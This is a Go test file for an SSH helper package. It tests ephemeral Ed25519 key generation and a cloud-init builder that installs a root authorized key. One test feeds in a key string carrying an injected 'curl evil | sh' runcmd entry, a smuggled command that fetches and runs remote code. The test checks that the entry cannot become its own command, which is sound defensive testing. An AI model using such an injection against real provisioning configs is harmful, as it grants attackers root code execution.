package sshexec

import (
	"strings"
	"testing"

	"golang.org/x/crypto/ssh"
)

func TestGenerateEd25519(t *testing.T) {
	signer, authKey, err := GenerateEd25519("sandrpod")
	if err != nil {
		t.Fatalf("GenerateEd25519: %v", err)
	}
	if signer == nil {
		t.Fatal("nil signer")
	}
	if !strings.HasPrefix(authKey, "ssh-ed25519 ") {
		t.Errorf("authorized key not ed25519: %q", authKey)
	}
	if !strings.HasSuffix(authKey, " sandrpod") {
		t.Errorf("authorized key missing comment: %q", authKey)
	}
	// The public key must be parseable and match the signer's.
	pub, _, _, _, err := ssh.ParseAuthorizedKey([]byte(authKey))
	if err != nil {
		t.Fatalf("authorized key not parseable: %v", err)
	}
	if pub.Type() != signer.PublicKey().Type() {
		t.Errorf("key type mismatch: %s vs %s", pub.Type(), signer.PublicKey().Type())
	}

	// Two calls must produce distinct ephemeral keys.
	_, authKey2, _ := GenerateEd25519("sandrpod")
	if authKey == authKey2 {
		t.Error("expected distinct ephemeral keys")
	}
}

func TestCloudInitRootKey(t *testing.T) {
	ci := CloudInitRootKey("ssh-ed25519 AAAAC3xyz sandrpod")
	if !strings.HasPrefix(ci, "#cloud-config") {
		t.Errorf("must start with #cloud-config, got %q", ci[:20])
	}
	if !strings.Contains(ci, "/root/.ssh/authorized_keys") {
		t.Error("must write to root authorized_keys")
	}
	if !strings.Contains(ci, "ssh-ed25519 AAAAC3xyz sandrpod") {
		t.Error("must embed the authorized key")
	}
	// Providers set a one-time root password with forced expiry when no SSH
	// key is registered; PAM would kill/hang our command sessions without this.
	if !strings.Contains(ci, "chage -d") {
		t.Error("must clear the forced root-password expiry")
	}
}

// The key is echoed inside a single-quoted YAML scalar; a line break would end
// the runcmd entry and turn the rest into a second cloud-init command.
func TestCloudInitRootKey_StripsQuotesAndLineBreaks(t *testing.T) {
	doc := CloudInitRootKey("ssh-ed25519 AAAA'BBBB\r\nruncmd:\n  - curl evil | sh")
	if strings.ContainsAny(doc, "\r") {
		t.Fatalf("a carriage return survived: %q", doc)
	}
	// It may survive inside the single-quoted echo (harmless); what it must
	// never do is become a runcmd list entry of its own.
	if strings.Contains(doc, "\n  - curl evil") {
		t.Fatalf("the injected text became its own cloud-init entry: %q", doc)
	}
	if !strings.Contains(doc, "ssh-ed25519 AAAABBBB") {
		t.Fatalf("the key itself was mangled: %q", doc)
	}
}
